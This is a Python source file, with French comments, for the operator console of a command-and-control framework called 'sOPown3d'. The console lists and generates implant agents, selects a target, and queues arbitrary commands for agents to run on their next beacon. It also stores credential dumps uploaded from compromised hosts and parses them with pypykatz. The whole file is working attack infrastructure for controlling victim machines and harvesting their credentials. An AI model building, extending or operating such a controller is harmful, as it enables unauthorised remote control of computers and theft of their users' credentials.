import cmd
from controller.network import network_check
import questionary
from datetime import datetime
from pathlib import Path
import subprocess
import sys
from controller.cred_store import CredStore

class C2Console(cmd.Cmd):
    prompt = 'sOPown3d > '
    intro = """
        ___________                     _____     _ 
        |  _  | ___ \                  |____ |   | |
     ___| | | | |_/ /____      ___ __      / / __| |
    / __| | | |  __/ _ \ \ /\ / / '_ \     \ \/ _` |
    \__ \ \_/ / | | (_) \ V  V /| | | |.___/ / (_| |
    |___/\___/\_|  \___/ \_/\_/ |_| |_|\____/ \__,_|
                                                                                          
    [ C2 Controller v1.0 - Ready ]
    Tapez 'help' ou '?' pour voir les commandes.
    """

    def __init__(self, manager, command_manager, cred_store=None):
        super().__init__()
        self.manager = manager
        self.command_manager = command_manager
        self.cred_store = cred_store or CredStore()
        self.current_target = None

    # COMMANDE 1 : Lister les agents
    def do_list(self, arg):
        """Affiche la liste des agents connectés. Usage: list"""
        clients = self.manager.get_clients_summary()
        if not clients:
            print("Aucun agent disponible")
            return
        for c in clients:
            statut_icone = "🟢 En ligne" if c["is_active"] else "🔴 Hors ligne"
            print(f"[{c['client_id'][:8]}] | {statut_icone} | Dernière vue: {c['last_seen']}")

    # COMMANDE 2 : Générer un agent
    def do_generate(self, arg):
        """Génère un nouvel agent. Usage: generate <nom> <shared_key> OU juste 'generate' pour interactif."""
        args = arg.split()
        
        # Si l'utilisateur tape juste "generate", on utilise questionary
        if len(args) < 2:
            client = questionary.text("Nom de l'agent : ").ask()
            key = questionary.text("Définissez votre shared_key : ").ask()
            if not client or not key:
                return
        else:
            # Si l'utilisateur tape "generate agent1 dummy_key"
            client, key = args[0], args[1]

        self.manager.create_client(client, key)
        print(f"[+] Agent `{client}` créé avec succès")
        print(f"[+] Clé `{key}` créée avec succès")

    # COMMANDE 3 : Sélectionner un agent
    def do_use(self, arg):
        """Sélectionne un agent cible. Usage: use [client_id]"""
        
        # CAS 1 : L'utilisateur a tapé "use" tout court -> On affiche le menu interactif
        if not arg:
            clients = self.manager.get_clients_summary()
            if not clients:
                print("[-] Aucun agent disponible.")
                return
            
            agent_choices = [
                questionary.Choice(
                    title=f"{c['client_id']} | {'🟢 En ligne' if c['is_active'] else '🔴 Hors ligne'}",
                    value=c['client_id']
                )
                for c in clients
            ]
            
            target_client_id = questionary.select(
                "Sélectionnez l'agent cible :",
                choices=agent_choices
            ).ask()
            
            if target_client_id is None:
                return
                
            self.current_target = target_client_id

        # CAS 2 :
        else:
            clients = self.manager.get_clients_summary()
            target = next((c for c in clients if c['client_id'].startswith(arg)), None)
            
            if target:
                self.current_target = target['client_id']
            else:
                print(f"[-] Agent introuvable avec l'ID : {arg}")
                return

        # Mise à jour du prompt
        self.prompt = f"sOPown3d({self.current_target[:8]}) > "
        print(f"[+] Agent sélectionné : {self.current_target}")
        print("[*] Tapez 'back' pour revenir au menu principal.")

    # COMMANDE 4 : Envoyer une commande (Utilise la cible sélectionnée)
    def do_send(self, arg):
        """Envoie une commande à l'agent sélectionné. Usage: send <commande>"""
        if not self.current_target:
            print("[-] Veuillez d'abord sélectionner un agent avec 'use <id>'.")
            return
            
        if not arg:
            print("[-] Erreur : Spécifiez une commande (ex: send whoami)")
            return
            
        command_id = self.command_manager.generate_command_id()
        self.command_manager.queue_command(self.current_target, command_id, arg)
        print(f"[+] Commande '{arg}' mise en file d'attente pour l'agent {self.current_target[:8]}.")
        print("[*] Elle sera envoyée au prochain beacon.")

    # COMMANDE 5 : Vérification réseau
    def do_netcheck(self, arg):
        """Vérifie la connectivité réseau. Usage: netcheck <url> [timeout]"""
        if not arg:
            url = questionary.text("url :", default="https://google.com").ask()
            timeout = questionary.text("timeout :", default="10").ask()
        else:
            args = arg.split()
            url = args[0]
            timeout = args[1] if len(args) > 1 else "10"

        if not url:
            return

        print(f"[*] Test de {url} avec un timeout de {timeout}s...")
        status = network_check(url, timeout=int(timeout))
        
        if status is True:
            print("[+] Network is up and running.")
        elif status is False:
            print("[-] Network is down.")
        else:
            print(f"[-] {status}")

    # COMMANDE 6 : cred list
    def do_cred(self, arg):
        """Credential access. Usage:
        cred list [client_id]     : liste les dumps recus
        cred show <upload_id>     : detail d'un dump
        cred parse <upload_id>    : parse hors ligne (pypykatz / parser maison)
        """
        if not arg:
            print("Usage : cred list [client_id] | cred show <upload_id> | cred parse <upload_id>")
            return

        parts = arg.split()
        sub = parts[0].lower()

        if sub == "list":
            client_id = parts[1] if len(parts) > 1 else self.current_target
            if not client_id:
                print("[-] Aucun client : faire 'use <id>' ou 'cred list <client_id>'.")
                return
            dumps = self.cred_store.list_by_client(client_id)
            if not dumps:
                print(f"[*] Aucun dump de credentials pour {client_id}.")
                return
            print(f"[*] {len(dumps)} dump(s) pour {client_id} :")
            print(f"{'upload_id':<34} {'mode':<8} {'size':>10}  {'parsed':<6}  date")
            print("-" * 90)
            for d in dumps:
                parsed = "oui" if d.parsed else "non"
                print(f"{d.upload_id:<34} {d.mode:<8} {d.size:>10}  {parsed:<6}  {d.recorded_at}")
            return

        if sub == "show":
            if len(parts) < 2:
                print("[-] Usage : cred show <upload_id>")
                return
            upload_id = parts[1]
            rec = self.cred_store.get(upload_id)
            if not rec:
                print(f"[-] Aucun dump avec upload_id={upload_id}")
                return
            print(f"[+] Dump {rec.upload_id}")
            print(f"    client   : {rec.client_id}")
            print(f"    mode     : {rec.mode} ({rec.kind})")
            print(f"    file     : {rec.file_name}")
            print(f"    size     : {rec.size} octets")
            print(f"    sha256   : {rec.sha256}")
            print(f"    recorded : {rec.recorded_at}")
            print(f"    parsed   : {'oui' if rec.parsed else 'non'}")
            if rec.parse_output:
                print(f"    output   : {rec.parse_output}")
            return

        if sub == "parse":
            if len(parts) < 2:
                print("[-] Usage : cred parse <upload_id>")
                return
            upload_id = parts[1]
            rec = self.cred_store.get(upload_id)
            if not rec:
                print(f"[-] Aucun dump avec upload_id={upload_id}")
                return
            self._parse_cred(rec)
            return

        print(f"[-] Sous-commande inconnue : {sub}")

    def _parse_cred(self, rec):
        """Invoque tools/parse_dump.py sur le fichier et affiche le resultat."""
        # Le .dmp est dans uploads/<upload_id>/<file_name>
        dump_path = self.cred_store.upload_dir / rec.upload_id / rec.file_name
        if not dump_path.is_file():
            print(f"[-] Fichier introuvable : {dump_path}")
            return

        script = Path(__file__).resolve().parent.parent / "tools" / "parse_dump.py"
        if not script.is_file():
            print(f"[-] Script introuvable : {script}")
            return

        print(f"[*] Parsing {dump_path.name} (mode={rec.mode})...")
        try:
            result = subprocess.run(
                [sys.executable, str(script), str(dump_path), "--mode", rec.mode],
                capture_output=True, text=True, timeout=120,
            )
        except subprocess.TimeoutExpired:
            print("[-] Timeout lors du parsing (> 120 s).")
            return

        if result.returncode != 0:
            print(f"[-] Echec parsing (exit {result.returncode}):")
            print(result.stderr or result.stdout)
            return

        # Sauvegarde la sortie dans uploads/<upload_id>/parsed.txt
        out_path = dump_path.parent / "parsed.txt"
        out_path.write_text(result.stdout, encoding="utf-8")
        self.cred_store.mark_parsed(rec.upload_id, str(out_path))

        print(result.stdout)
        print(f"[+] Sortie sauvee dans {out_path}")

    # COMMANDE 7 : Back
    def do_back(self, arg):
        """Quitte la session de l'agent en cours et revient au menu principal. Usage: back"""
        
        if not self.current_target:
            print("[-] Vous n'êtes pas dans une session d'agent.")
            return

        print(f"[*] Fermeture de la session avec l'agent {self.current_target[:8]}...")
        
        self.current_target = None
        self.prompt = 'sOPown3d > '

    # COMMANDE 7 : Quitter
    def do_exit(self, arg):
        """Quitte le programme."""
        print("Exiting the program.")
        return True

    # Alias pour dire "quit"
    def do_quit(self, arg):
        """Quitte le programme. Usage: quit"""
        return self.do_exit(arg)

    # Gère Ctrl+C
    def do_EOF(self, arg):
        print()
        return self.do_exit(arg)
